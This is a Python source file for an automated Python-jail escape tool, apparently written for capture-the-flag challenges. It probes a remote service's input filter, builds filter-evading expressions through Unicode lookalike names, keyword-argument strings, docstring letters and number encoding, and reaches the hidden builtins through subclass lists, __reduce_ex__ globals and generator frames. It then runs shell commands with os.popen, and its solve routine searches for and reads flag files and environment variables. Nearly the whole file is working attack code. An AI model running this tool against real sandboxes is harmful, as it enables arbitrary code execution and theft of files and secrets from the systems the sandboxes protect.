"""Out of a Python jail: writes the escape from pieces that pass its filter, which it learns by asking.

    io = Conn("nc host 1337"); j = pyjail(io.ask)      # run: function(line) -> what the jail answers
    print(j.sh("ls -la; cat flag*")); print(j.read("/flag")); print(j.payload)

With the source at hand give the filter too, which saves most of the questions: pyjail(io.ask, ok=lambda s: not any(w in s for w in BAD))."""
import ast
import html
import keyword
import re

NAMES = ("print", "chr", "getattr", "open", "eval", "exec", "__import__", "input", "breakpoint", "bytes", "dict", "list", "str", "len",
         "next", "vars", "globals", "help", "license", "exit", "__builtins__")
SUSPECTS = ("import", "__", "os", "eval", "exec", "open", "system", "flag", "getattr", "read", "globals", "subclasses", "builtins", "class",
            "'", '"', "\\", ".", "[", "(", "_", "chr", "popen", "=", "+", "0", "1", "{", " ")
ERROR = re.compile(r"(?i)\b\w*error\b|traceback|invalid syntax|unterminated|unexpected|not defined|was never closed|\beof\b")


class Stuck(Exception):
    """Nothing that the filter lets through does this."""


class Pieces:
    """Expressions built from alternatives: the first that passes the filter is used."""
    most = None                                              # longest line the service takes

    def __init__(self):
        self.memo, self.passes = {}, {}

    def ok(self, piece):
        if self.most and len(piece) > self.most:
            return False
        if piece not in self.passes:
            self.passes[piece] = self.allowed(piece)
        return self.passes[piece]

    def pick(self, options, shortest=False):
        """options: texts, or functions that make one and may be Stuck themselves."""
        best = None
        for o in options:
            try:
                o = o() if callable(o) else o
            except Stuck:
                continue
            if o and (best is None or len(o) < len(best)) and self.ok(o):
                best = o
                if not shortest or len(o) < 12:
                    break
        if best is None:
            raise Stuck
        return best

    def once(self, key, options):
        if key not in self.memo:
            self.memo[key] = Stuck(str(key))                 # what asks for itself on the way gets no answer
            try:
                self.memo[key] = self.pick(options(), shortest=bool(self.most))
            except Stuck as e:
                self.memo[key] = e
        if isinstance(self.memo[key], Stuck):
            raise self.memo[key]
        return self.memo[key]

    def split(self, word, write, join="+", least=1):
        """A word in as few parts as pass: write(part) makes the expression of one part."""
        try:
            return write(word)
        except Stuck:
            if len(word) <= least:
                raise
        half = len(word) // 2
        for cut in sorted(range(1, len(word)), key=lambda i: abs(i - half)):
            try:
                return write(word[:cut]) + join + write(word[cut:])
            except Stuck:
                continue
        half = max(1, half)
        return self.split(word[:half], write, join) + join + self.split(word[half:], write, join)


class Jail(Pieces):
    def __init__(self, run, ok=None, show=print):
        super().__init__()
        self.run, self.given, self.show = run, ok, show or (lambda *a: None)
        self.no, self.have, self.wrap, self.free = set(), {}, None, False
        self.payload = ""
        self.look()

    # -- what kind of jail it is
    def answer(self, line):
        return str(self.run(line) or "")

    @staticmethod
    def _norm(reply, sent):
        return re.sub(r"\d+", "#", reply.replace(sent, "<sent>") if len(sent) > 1 else reply).strip()

    def look(self):
        if self.given is None:
            # what it says to plain mistakes; the last two may themselves be refused, so only a real error counts there
            plain = self._norm(self.answer("zzqx"), "zzqx")
            controls = {plain} | {r for r in (self._norm(self.answer(x), x) for x in (")(", "zzqx zzqx")) if ERROR.search(r)}
            if any(not self.answer(x) for x in ("1", "()")):
                controls.add("")                              # it says nothing about a value: silence is no refusal
            seen = {}
            for s in SUSPECTS:
                said = self.answer(s)
                r = self._norm(said, s)
                if s.isdigit() and s in said:
                    continue
                if r not in controls and not ERROR.search(r) and not re.search(r"^\W*<(built-in|class|module|function)|^\s*[\[({'\"\d]", said):
                    seen[r] = seen.get(r, 0) + 1
            if seen:
                top = max(seen, key=seen.get)
                self.no = {r for r in seen if r == top or seen[r] > 1 or re.search(r"(?i)block|bad|forbid|illegal|allow|denied|nope|hack|banned|detect|filter|invalid", r)}
            long = self._norm(self.answer("z" * 1500), "z" * 1500)
            if long != plain and not ERROR.search(long):
                self.no.add(long)                            # what it says to a line that is too long
        self.allowed = self.given or (lambda s: self._norm(self.answer(s), s) not in self.no)
        if not self.allowed("z" * 1500):
            low, high = 1, 1500
            while high - low > 1:
                mid = (low + high) // 2
                low, high = (mid, high) if self.allowed("z" * mid) else (low, mid)
            self.most = low if low > 1 else None             # (a z that is refused says nothing about length)
        for wrap, test, want in ((lambda e: e, "7*191", "1337"), (lambda e: f"print({e})", "7*191", "1337"), (lambda e: e, "[()]", "[()]"),
                                 (lambda e: f"print({e})", "[()]", "[()]")):
            if self.ok(wrap(test)) and want in self.answer(wrap(test)):
                self.wrap = wrap
                break
        self.show(f"jail: {'answers with the value' if self.wrap and self.wrap('x') == 'x' else 'print() shows values' if self.wrap else 'shows no values'}; "
                  f"{'no length limit seen' if not self.most else f'at most {self.most} characters'}; "
                  + ("filter given" if self.given else f"refusal looks like {sorted(self.no)[0]!r}" if self.no else "no filter seen"))
        self.wrap = self.wrap or (lambda e: e)
        for n in NAMES:
            if self.ok(self.wrap(n)):
                r = self.answer(self.wrap(n))
                if re.search(r"<(built-in|class|function|module|bound)|Type \w+\(\)|Use \w+\(\)|^\{", r) and not re.search("NameError|not defined", r):
                    self.have[n] = r
        self.show(f"names that are there: {' '.join(self.have) or 'none'}")

    # -- building blocks
    def num(self, n):
        return self.once(("num", n), lambda: [str(n), hex(n), lambda: self._count(n)])

    def _count(self, n):
        t = self.pick(["(not())", "(()==())", "([]==[])", "True"])
        if n == 0:
            return self.pick([f"({t}^{t})", f"({t}-{t})", f"(not{t})", "len([])"])

        def grow(k, twice):
            if k <= 3:
                return "(" + "+".join([t] * k) + ")"
            half = twice(grow(k // 2, twice))
            return f"({half}+{t})" if k % 2 else half
        one = f"(+{t})" if n == 1 else None
        return self.pick([one, lambda: grow(n, lambda x: f"({x}<<{t})"), lambda: grow(n, lambda x: f"({x}*({t}+{t}))"),
                          lambda: "(" + "-~" * n + f"({t}^{t}))" if n < 60 else None, lambda: "+".join([t] * n) if n < 60 else None])

    def attr(self, o, name):
        def wide():                                          # other letters that Python reads as the same name
            return f"{o}." + name[:1] + "".join(chr(ord(c) + 0xfee0) if c.isalnum() else c for c in name[1:])
        o = f"({o})" if re.fullmatch(r"\d+", o) else o
        return self.pick([f"{o}.{name}", wide, lambda: f"getattr({o},{self.text(name)})" if "getattr" in self.have else None,
                          lambda: f"{o}.__getattribute__({self.text(name)})"])

    def item(self, o, k):
        return self.pick([f"{o}[{k}]", f"{o}.__getitem__({k})", f"{o}.get({k})", f"{o}.pop({k})"])

    def text(self, s):
        """An expression whose value is the string s."""
        def quoted(q, write):
            return lambda: q + write(s) + q
        plain = s.isprintable() and "\\" not in s
        return self.once(("text", s), lambda: [
            *(f"{q}{s}{q}" for q in "'\"" if plain and q not in s),
            *(lambda q=q: self.split(s, lambda part: self.pick([f"{q}{part}{q}"]), "") for q in "'\"" if plain and q not in s),
            *(quoted(q, lambda s: "".join(f"\\x{b:02x}" for b in s.encode())) for q in "'\"" if s.isascii()),
            *(quoted(q, lambda s: "".join(f"\\{b:03o}" for b in s.encode())) for q in "'\"" if s.isascii()),
            lambda: self._names(s) if re.fullmatch(r"[A-Za-z_]\w*", s) else None,
            lambda: "+".join(f"chr({self.num(ord(c))})" for c in s) if "chr" in self.have else None,
            lambda: self._number(s),
            lambda: self._docs(s),
            lambda: "+".join(self._names(p) if re.match("[A-Za-z_]", p) else self._docs(p) for p in re.findall(r"[A-Za-z_]\w*|[^A-Za-z_]+", s))]
            if len(s) < 16 else self._long(s, plain))

    def _long(self, s, plain):
        """The ways that stay short for a whole line of code."""
        return [*(f"{q}{s}{q}" for q in "'\"" if plain and q not in s),
                *(lambda q=q: self.split(s, lambda part: self.pick([f"{q}{part}{q}"]), "") for q in "'\"" if plain and q not in s),
                *(lambda q=q: q + "".join(f"\\x{b:02x}" for b in s.encode()) + q for q in "'\"" if s.isascii()),
                lambda: self._number(s),
                lambda: "+".join(f"chr({self.num(ord(c))})" for c in s) if "chr" in self.have else None,
                lambda: self._docs(s)]
    def _names(self, word):
        """Keyword arguments become strings without a quote: [*dict(flag=1)][0]"""
        d = "dict" if "dict" in self.have and self.ok("dict") else self.attr("{}", "__class__")
        val = self.pick(["1", "()", "[]"])

        def one(part):
            if keyword.iskeyword(part) or not part.isidentifier():
                raise Stuck
            return self.pick([lambda: f"[*{d}({part}={val})][{self.num(0)}]", f"max({d}({part}={val}))" if "len" in self.have else None,
                              lambda: self.item(f"[*{d}({part}={val})]", self.num(0))])
        return self.split(word, one)

    def _number(self, s):
        """One big number holds the whole text."""
        data = s.encode()
        n = self.pick([str(int.from_bytes(data, "big")), hex(int.from_bytes(data, "big"))])
        big = self.pick(["'big'", '"big"', lambda: self._names("big"), lambda: self._docs("big")])
        return self.attr(self.attr(f"({n})", "to_bytes") + f"({self.num(len(data))},{big})", "decode") + "()"

    def _docs(self, s):
        """Single letters out of texts that every Python carries."""
        if "docs" not in self.memo:
            self.memo["docs"] = []
            for o in ("()", "[]", "{}", "(1)", "{}.__class__", "().__class__.__base__"):
                try:
                    expr = self.attr(o, "__doc__") if "." not in o else self.attr(f"({o})", "__doc__")
                    said = self.answer(self.wrap(expr)).strip()
                except Stuck:
                    continue
                m = re.search(r"'.*|\".*", said, re.S) if self.wrap("x") == "x" else None
                body = said
                if m:
                    body = m.group(0)
                    for end in (body, body.rstrip("\\") + body[0], body[:-1] + body[0], body[:-2] + body[0]):       # it may be cut off
                        try:
                            body = ast.literal_eval(end)
                            break
                        except (SyntaxError, ValueError):
                            continue
                if len(body) > 20:
                    self.memo["docs"].append((expr, body))
        out = []
        for c in s:
            out.append(self.pick([lambda e=e, t=t: self.item(e, self.num(t.index(c))) for e, t in self.memo["docs"] if c in t]))
        return "+".join(out)

    # -- the real builtins
    def builtins(self):
        """(expression, "dict" or "module") of Python's own functions, wherever they can still be reached."""
        if "builtins" in self.memo:
            return self.memo["builtins"]

        def self_of(name):
            return self.attr(name, "__self__"), "module"

        def reduce(o):
            g = self.attr(self.item(self.attr(o, "__reduce_ex__") + f"({self.num(2)})", self.num(0)), "__globals__")
            return self.item(g, self.text("__builtins__")), "dict"

        def subclass(name):
            all_ = self.attr(self.attr(self.attr("()", "__class__"), "__base__"), "__subclasses__") + "()"
            c = self.pick([lambda: f"[c for c in {all_} if {self.attr('c', '__name__')}=={self.text(name)}][{self.num(0)}]",
                           lambda: f"[c for(c)in({all_})if({self.attr('c', '__name__')}=={self.text(name)})][{self.num(0)}]"])
            return self.item(self.attr(self.attr(c, "__init__"), "__globals__"), self.text("__builtins__")), "dict"

        def frame():
            f = self.attr(self.attr(self.attr(self.attr("x", "gi_frame"), "f_back"), "f_back"), "f_builtins")
            z = self.num(0)
            return self.pick([f"[*[g:=[],g.append({f} for x in g)][{z}][{z}]][{z}]"]), "dict"
        ways = [lambda n=n: self_of(n) for n in ("print", "chr", "len", "open", "getattr", "eval", "exec", "input", "next") if n in self.have]
        ways += [lambda: ("__builtins__", "module" if "module" in self.have["__builtins__"] else "dict")] if "__builtins__" in self.have else []
        ways += [lambda o=o: reduce(o) for o in ("()", "[]", "{}")] + [frame] + [lambda n=n: subclass(n) for n in ("_wrap_close", "_ModuleLock", "catch_warnings")]
        for way in ways:
            try:
                expr, kind = way()
                test = self.wrap(self.item(expr, self.text("len")) if kind == "dict" else self.attr(expr, "len"))
                if self.ok(test) and "function len" in html.unescape(self.answer(test)):
                    self.show(f"builtins reached through {expr}")
                    self.memo["builtins"] = expr, kind
                    return expr, kind
            except Stuck:
                continue
        raise Stuck("no way to the builtins passes the filter")

    def fn(self, name):
        if name in self.have and self.ok(name):
            return name
        expr, kind = self.builtins()
        return self.item(expr, self.text(name)) if kind == "dict" else self.pick([lambda: self.attr(expr, name), lambda: self.item(
            self.attr(expr, "__dict__"), self.text(name))])

    # -- use
    def lines(self, code):
        """Every line that makes the jail work out this Python expression, the simplest first."""
        yield lambda: code
        if self.free:
            return

        def through_eval(form):
            def make():
                if "eval" in self.have and self.ok("eval") and "__import__" in self.have:
                    return f"eval({self.text(code)})"
                expr, kind = self.builtins()
                if kind == "module":
                    return f"{self.fn('eval')}({self.text(code)},{self.attr(expr, '__dict__')})"
                return form(expr, self.text("eval"), self.text(code))
            return make
        yield through_eval(lambda b, e, t: f"(b:={b})[{e}]({t},b)")
        yield through_eval(lambda b, e, t: f"[b[{e}]({t},b)for(b)in[{b}]][{self.num(0)}]")
        yield through_eval(lambda b, e, t: f"{b}[{e}]({t},{b})")
        m = re.fullmatch(r"open\((['\"])(.*)\1\)\.read\(\)", code)
        if m:
            yield lambda: f"[*{self.fn('open')}({self.text(m.group(2))})]"
        m = re.fullmatch(r"__import__\('os'\)\.popen\((.*)\)\.read\(\)", code, re.S)
        if m:
            yield lambda: self.attr(self.attr(f"{self.fn('__import__')}({self.text('os')})", "popen") + f"({self.text(ast.literal_eval(m.group(1)))})", "read") + "()"

    def py(self, code):
        """The value of a Python expression, worked out outside the jail's limits."""
        last = ""
        for make in self.lines(code):
            try:
                line = self.wrap(make())
            except Stuck:
                continue
            if self.ok(line):
                got = self.answer(line)
                if not ERROR.search(got[:200]) or "print" in line and not got:
                    self.payload = line
                    if self.wrap("x") == "x" and got[:1] in "'\"":
                        try:
                            return str(ast.literal_eval(got))
                        except (SyntaxError, ValueError):
                            return got.replace("\\n", "\n")
                    return got
                last = got
        raise Stuck(f"no way found for {code!r}" + (f"; the last answer was {last[:200]!r}" if last else ""))

    def sh(self, cmd):
        return self.py(f"__import__('os').popen({cmd!r}).read()")

    def read(self, path):
        return self.py(f"open({path!r}).read()")

    def unlock(self):
        """Short words that hand over a line without the filter."""
        proof = "7*191#" + "import os.system'\"" * (1 + (self.most or 0) // 17)      # no filter and no limit would let this through
        for word in ("breakpoint()", "exec(input())", "eval(input())"):
            if self.have and word[:word.index("(")] not in self.have or not self.ok(word):
                continue
            for wrap in (lambda e: e, lambda e: f"print({e})"):
                if "1337" in self.answer(word + "\n" + (proof if wrap("x") == "x" else "print(7*191)" + proof[5:])):
                    ask = self.run
                    if not word.startswith("b"):             # these take one line each time
                        self.run = lambda line: ask(word + "\n" + line)
                    self.wrap, self.free, self.allowed, self.most = wrap, True, (lambda s: True), None
                    self.passes.clear()
                    self.memo.clear()
                    self.show(f"unfiltered after {word}")
                    return word
        return ""

    def solve(self):
        """Looks for a flag file; returns what it read."""
        out = []
        for cmd in ("cat flag* /flag* 2>/dev/null; ls", "cat $(find / -name '*flag*' -type f -size -9 -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -5); env | grep -i flag"):
            try:
                out.append(self.sh(cmd))
                if "{" in out[-1]:
                    break
            except Stuck:
                break
        if not "".join(out).strip():
            for path in ("flag.txt", "/flag.txt", "flag", "/flag", "../flag.txt"):
                try:
                    out.append(self.read(path))
                    if out[-1].strip():
                        break
                except Stuck:
                    continue
        return "\n".join(x for x in out if x.strip())


def pyjail(run, ok=None, show=print):
    """A Jail that has been looked at; .solve() reads the flag file, .sh(command), .read(path) and .py(expression) do as asked,
    .payload is the last line that worked."""
    j = Jail(run, ok, show)
    try:
        j.sh("echo 1")
    except Stuck:
        if not j.unlock():
            j.show("no way to a shell found; j.py(expression) and j.text(string) may still help by hand")
    return j
